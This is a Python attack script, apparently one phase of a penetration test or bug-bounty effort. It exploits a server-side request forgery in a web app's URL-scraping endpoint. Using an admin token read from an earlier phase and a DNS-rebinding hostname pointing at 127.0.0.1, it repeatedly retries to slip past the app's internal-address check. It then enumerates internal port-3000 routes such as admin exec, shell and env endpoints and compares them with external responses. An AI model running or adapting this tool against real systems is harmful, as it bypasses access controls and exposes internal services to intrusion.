#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase18: compare external (nginx) vs internal (:3000 via DNS-rebinding SSRF) status codes
for every known endpoint + candidate internal-only routes."""
import json, os, re, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
HOST = "68f89c4b.7f000001.rbndr.us"
EV = os.path.join(HERE, "evidence")
os.makedirs(EV, exist_ok=True)

# 1) build candidate list: known endpoints (strip trailing '/', replace :id placeholders) + extras
cands = []
for line in open(os.path.join(ROOT, "phase2", "endpoints_bbr.txt"), encoding="utf-8"):
    p = line.strip()
    if not p.startswith("/api/"):
        continue
    p2 = re.sub(r":[A-Za-z0-9_]+", "1", p).rstrip("/")
    if p2 not in cands:
        cands.append(p2)
extras = [
    "/api/license", "/api/license/verify", "/api/license/activate", "/api/license/status",
    "/api/license/check", "/api/license/update", "/api/license/renew", "/api/license/download",
    "/api/license/key", "/api/license/list", "/api/license/validate",
    "/api/health", "/api/status", "/api/version", "/api/debug", "/api/config", "/api/env",
    "/api/metrics", "/api/system", "/api/internal", "/api/internal/health", "/api/internal/status",
    "/api/admin/backup", "/api/admin/logs", "/api/admin/export", "/api/admin/exec", "/api/admin/shell",
    "/api/admin/cmd", "/api/admin/system", "/api/admin/settings", "/api/admin/env", "/api/admin/debug",
    "/api/admin/config", "/api/admin/monitoring", "/api/admin/upload-config", "/api/admin/license",
    "/api/admin/dashboard", "/api/admin/overview", "/api/admin/stats", "/api/admin/server",
    "/api/admin/maintenance", "/api/admin/restart", "/api/admin/update", "/api/admin/test-email",
    "/api/admin/test-sms", "/api/admin/test-telegram", "/api/admin/test-oss",
    "/api/meeting-app/generate", "/api/meeting-app/status", "/api/meeting-app/config",
    "/metrics", "/health", "/status", "/debug", "/env", "/version",
]
for e in extras:
    if e not in cands:
        cands.append(e)

# 2) external baseline (no token, then with token only if differs)
external = {}
for p in cands:
    r = send("GET", p, proxy=P, timeout=20)
    ct = ((r.get("headers") or {}).get("content-type") or "").split(";")[0]
    external[p] = {"status": r.get("status"), "ct": ct, "len": len(r.get("body") or b"")}
    time.sleep(0.08)
json.dump(external, open(os.path.join(EV, "p18_external_baseline.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("[ext] done", len(external), "4xx/5xx:", sum(1 for v in external.values() if (v["status"] or 0) >= 400), flush=True)

# 3) internal probe via caiji + DNS rebinding; retry until a definitive answer
def internal_status(path, max_tries=30):
    for i in range(max_tries):
        url = "http://%s:3000%s" % (HOST, path)
        try:
            r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=22)
            j = jbody(r, 1200) or {}
        except Exception as e:
            time.sleep(0.4); continue
        msg = str(j.get("msg") or "")
        if "不允许访问内网地址" in msg:
            time.sleep(0.25); continue
        if "network timeout" in msg:
            time.sleep(0.25); continue
        if j.get("code") == 0:
            d = j.get("data") or {}
            return {"status": 200, "title": d.get("title"), "source": d.get("source"),
                    "finalUrl": d.get("finalUrl"), "desc": (d.get("description") or "")[:120],
                    "tries": i + 1}
        m = re.search(r"状态码\s*(\d{3})", msg)
        if m:
            return {"status": int(m.group(1)), "msg": msg, "tries": i + 1}
        return {"status": None, "msg": msg, "tries": i + 1}
    return {"status": None, "msg": "no definitive response after %d tries" % max_tries, "tries": max_tries}

internal = {}
out_path = os.path.join(EV, "p18_internal_enum.json")
order = sorted(cands, key=lambda p: (0 if (external[p]["status"] or 0) >= 400 else 1, p))
for n, p in enumerate(order):
    res = internal_status(p)
    internal[p] = res
    ext = external[p]["status"]
    flag = ""
    if res.get("status") and ext != res.get("status"):
        flag = " <== DIFF"
    print("[%d/%d] ext=%s int=%s %s %s%s" % (n + 1, len(order), ext, res.get("status"),
          res.get("msg") or res.get("title") or "", ("tries=%s" % res.get("tries")), flag), flush=True)
    if (n + 1) % 10 == 0 or flag:
        json.dump({"external": external, "internal": internal}, open(out_path, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    time.sleep(0.15)
json.dump({"external": external, "internal": internal}, open(out_path, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved", out_path, flush=True)
